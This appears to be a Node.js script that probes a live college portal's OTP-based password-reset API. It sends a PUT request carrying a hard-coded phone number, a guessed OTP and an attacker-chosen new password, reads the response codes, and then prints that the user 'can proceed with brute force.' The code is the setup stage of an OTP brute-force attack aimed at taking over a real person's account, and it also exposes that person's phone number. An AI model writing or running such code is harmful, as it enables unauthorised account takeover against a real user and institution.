// Import node-fetch (version 3 uses ESM, but we can use dynamic import)
async function testAPI() {
    console.log('🧪 Testing API connectivity...\n');
    
    // Dynamic import for node-fetch v3
    const fetch = (await import('node-fetch')).default;
    
    const testOTP = '123456';
    const data = JSON.stringify({
        phone: "91-7070207533",
        otp: testOTP,
        newPassword: "@3Hashing"
    });

    try {
        console.log('📡 Sending test request with OTP: ' + testOTP);
        console.log('⏰ Timeout: 10 seconds\n');
        
        const controller = new AbortController();
        const timeout = setTimeout(() => controller.abort(), 10000);
        
        const response = await fetch('https://jiet.digiicampus.com/api/userManagement/change/password', {
            method: 'PUT',
            headers: {
                'Host': 'jiet.digiicampus.com',
                'Content-Type': 'application/json;charset=UTF-8',
                'User-Agent': 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/141.0.0.0 Safari/537.36',
                'Origin': 'https://jiet.digiicampus.com',
                'Referer': 'https://jiet.digiicampus.com/resetPasswordUsingOTP',
                'Content-Length': data.length
            },
            body: data,
            signal: controller.signal
        });
        
        clearTimeout(timeout);
        
        const responseText = await response.text();
        
        console.log('✅ API Response Received!');
        console.log(`📊 Status Code: ${response.status}`);
        console.log(`📝 Response Body: ${responseText}`);
        console.log(`\n${response.status === 400 ? '✓' : '⚠️'} Expected behavior: Status 400 for wrong OTP`);
        console.log(`${response.status === 200 ? '✓' : '⚠️'} Status 200 would mean correct OTP\n`);
        
        if (response.status === 0 || response.status >= 500) {
            console.log('❌ Server error or network issue detected!');
        } else {
            console.log('✅ API is working! You can proceed with brute force.');
        }
        
    } catch (error) {
        console.error('❌ NETWORK ERROR:', error.message);
        console.log('\n💡 Possible issues:');
        console.log('   - No internet connection');
        console.log('   - API server is down');
        console.log('   - Firewall blocking requests');
        console.log('   - DNS resolution failed');
        console.log('\n💡 Try:');
        console.log('   - Check internet: ping google.com');
        console.log('   - Check API: curl https://jiet.digiicampus.com');
        console.log('   - Use VPN if blocked');
    }
}

testAPI();
